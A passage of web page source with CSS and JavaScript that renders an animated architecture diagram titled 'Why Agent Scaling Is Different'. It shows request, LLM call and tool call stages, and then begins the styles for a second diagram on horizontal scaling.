    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1416px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 1416px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="5" data-step-current="5" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Ai Agents</p>
    <h1>Why Agent Scaling Is Different</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 1416 416" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="10-agent-infrastructure-3-3-title 10-agent-infrastructure-3-3-desc">
        <title id="10-agent-infrastructure-3-3-title">Why Agent Scaling Is Different</title>
        <desc id="10-agent-infrastructure-3-3-desc">Architecture diagram for Why Agent Scaling Is Different illustrating relationships across Request, CPU Work (50ms), Response, Request and 4 related components.</desc>
        <defs>
          <pattern id="10-agent-infrastructure-3-3-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="10-agent-infrastructure-3-3-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="10-agent-infrastructure-3-3-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="10-agent-infrastructure-3-3-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="10-agent-infrastructure-3-3-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#10-agent-infrastructure-3-3-dots)" opacity="0.55"/>
        <path class="dd-line-accent" d="M 224,228 H 260 V 232 H 356" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#10-agent-infrastructure-3-3-arrow-accent)"/>
        <path class="dd-line-muted" d="M 508,236 H 538 Q 544,236 544,230 V 230 Q 544,224 550,224 H 640" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-3-3-arrow)"/>
        <path class="dd-line-muted" d="M 224,128 H 273 Q 276,128 276,131 V 131 Q 276,134 279,134 H 356" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-3-3-arrow)"/>
        <path class="dd-line-muted" d="M 508,138 H 553 Q 560,138 560,131 V 131 Q 560,124 567,124 H 640" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-3-3-arrow)"/>
        <path class="dd-line-muted" d="M 792,120 H 820 Q 828,120 828,128 V 170 Q 828,178 836,178 H 924" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-3-3-arrow)"/>
        <path class="dd-line-muted" d="M 1076,182 H 1109 Q 1112,182 1112,185 V 185 Q 1112,188 1115,188 H 1208" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-3-3-arrow)"/>
        <path data-motion-item data-step="2" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 224,228 H 260 V 232 H 356"/>
        <g data-motion-item data-step="1" aria-label="Stage 1: Request, Request">
          <rect class="dd-mask" x="72" y="196" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="72" y="196" width="152" height="64" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="80" y="202" width="36" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="98" y="211" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">INPUT</text>
          <text class="dd-txt-ink" x="148" y="239" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Request</text>
          <rect class="dd-mask" x="72" y="96" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="72" y="96" width="152" height="64" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="80" y="102" width="36" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="98" y="111" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">INPUT</text>
          <text class="dd-txt-ink" x="148" y="139" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Request</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: CPU Work (50ms), LLM Call (3s)">
          <rect class="dd-mask" x="356" y="200" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="356" y="200" width="152" height="64" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="364" y="206" width="32" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="380" y="215" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CORE</text>
          <text class="dd-txt-ink" x="432" y="243" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">CPU Work (50ms)</text>
          <text class="dd-wm-accent" x="500" y="258" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
          <rect class="dd-mask" x="356" y="96" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="356" y="96" width="152" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="364" y="102" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="378" y="111" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="432" y="133" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">LLM Call (3s)</text>
          <text class="dd-txt-muted" x="432" y="151" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">95% I/O Waiting</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: Response, Tool Call (0.5s)">
          <rect class="dd-mask" x="640" y="196" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="640" y="196" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="648" y="202" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="662" y="211" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="716" y="239" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Response</text>
          <rect class="dd-mask" x="640" y="96" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="640" y="96" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="648" y="102" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="662" y="111" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="716" y="139" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Tool Call (0.5s)</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: LLM Call (2s)">
          <rect class="dd-mask" x="924" y="144" width="152" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="924" y="144" width="152" height="68" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="932" y="150" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="946" y="159" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="1000" y="181" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">LLM Call (2s)</text>
          <text class="dd-txt-muted" x="1000" y="199" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">95% I/O Waiting</text>
        </g>
        <g data-motion-item data-step="5" aria-label="Stage 5: Response">
          <rect class="dd-mask" x="1208" y="148" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="1208" y="148" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="1216" y="154" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="1230" y="163" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="1284" y="191" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Response</text>
        </g>
        <line class="dd-rule" x1="40" y1="364" x2="1376" y2="364" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="380" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-input" x="40" y="392" width="14" height="10" rx="2" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Input / actor</text>
        <rect class="dd-box-focal" x="150" y="392" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="170" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
        <rect class="dd-box-backend" x="270" y="392" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="290" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>5</span> of 5</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### Horizontal Scaling Architecture

```html preview title="Horizontal Scaling Architecture"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Horizontal Scaling Architecture</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
      --font-sans: 'Geist', system-ui, sans-serif;
      --font-sans-cjk: 'Geist', 'PingFang SC', 'Noto Sans SC', 'Noto Sans TC', 'Microsoft YaHei', sans-serif;
      --font-serif: 'Instrument Serif', 'Noto Serif', 'Noto Serif KR', 'Noto Serif TC', 'PingFang SC', serif;
      --font-mono: 'Geist Mono', ui-monospace, monospace;
      --motion-fast: 160ms;
      --motion-step: 420ms;
      --motion-hold: 560ms;
      --motion-total: 1680ms;
      --motion-ease: cubic-bezier(.2,.8,.2,1);
    }
    :root[data-theme="dark"] {
      color-scheme: dark;
      --color-paper: #2d3142;
      --color-paper-2: #393e53;
      --color-card: #393e53;
      --color-ink: #f5f5f5;
      --color-muted: #bfc0c0;
      --color-soft: #949eb2;
      --color-rule: rgba(245,245,245,0.12);
      --color-rule-solid: rgba(191,192,192,0.25);
      --color-accent: #f08a59;
      --color-accent-tint: rgba(240,138,89,0.12);
      --color-link: #739fdf;
    }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        color-scheme: dark;
        --color-paper: #2d3142;
        --color-paper-2: #393e53;
        --color-card: #393e53;
        --color-ink: #f5f5f5;
        --color-muted: #bfc0c0;
        --color-soft: #949eb2;
        --color-rule: rgba(245,245,245,0.12);
        --color-rule-solid: rgba(191,192,192,0.25);
        --color-accent: #f08a59;
        --color-accent-tint: rgba(240,138,89,0.12);
        --color-link: #739fdf;
      }
    }
    :root[data-theme="dark"] .dd-bg,
    :root[data-theme="dark"] .dd-mask { fill: #2d3142; }
    :root[data-theme="dark"] .dd-dot { fill: rgba(245,245,245,0.10); }
    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
    :root[data-theme="dark"] .dd-box-backend { fill: #393e53; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-box-store { fill: rgba(245,245,245,0.06); stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-box-external { fill: rgba(245,245,245,0.04); stroke: rgba(245,245,245,0.32); }
    :root[data-theme="dark"] .dd-box-input { fill: rgba(191,192,192,0.10); stroke: #949eb2; }
    :root[data-theme="dark"] .dd-box-optional { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.26); }
    :root[data-theme="dark"] .dd-box-security { fill: rgba(240,138,89,0.07); stroke: rgba(240,138,89,0.60); }
    :root[data-theme="dark"] .dd-tag-focal { stroke: rgba(240,138,89,0.55); }
    :root[data-theme="dark"] .dd-tag-ink { stroke: rgba(245,245,245,0.38); }
    :root[data-theme="dark"] .dd-tag-muted { stroke: rgba(191,192,192,0.45); }
    :root[data-theme="dark"] .dd-tag-soft { stroke: rgba(148,158,178,0.45); }
    :root[data-theme="dark"] .dd-txt-ink { fill: #f5f5f5; }
    :root[data-theme="dark"] .dd-txt-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-txt-soft { fill: #949eb2; }
    :root[data-theme="dark"] .dd-txt-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-txt-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-wm-ink { fill: rgba(245,245,245,0.06); }
    :root[data-theme="dark"] .dd-wm-accent { fill: rgba(240,138,89,0.10); }
    :root[data-theme="dark"] .dd-line-muted { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-line-soft { stroke: rgba(245,245,245,0.22); }
    :root[data-theme="dark"] .dd-line-accent { stroke: #f08a59; }
    :root[data-theme="dark"] .dd-line-link { stroke: #739fdf; }
    :root[data-theme="dark"] .dd-rule { stroke: rgba(245,245,245,0.12); }
    :root[data-theme="dark"] .dd-marker-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-marker-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1000px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 960px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
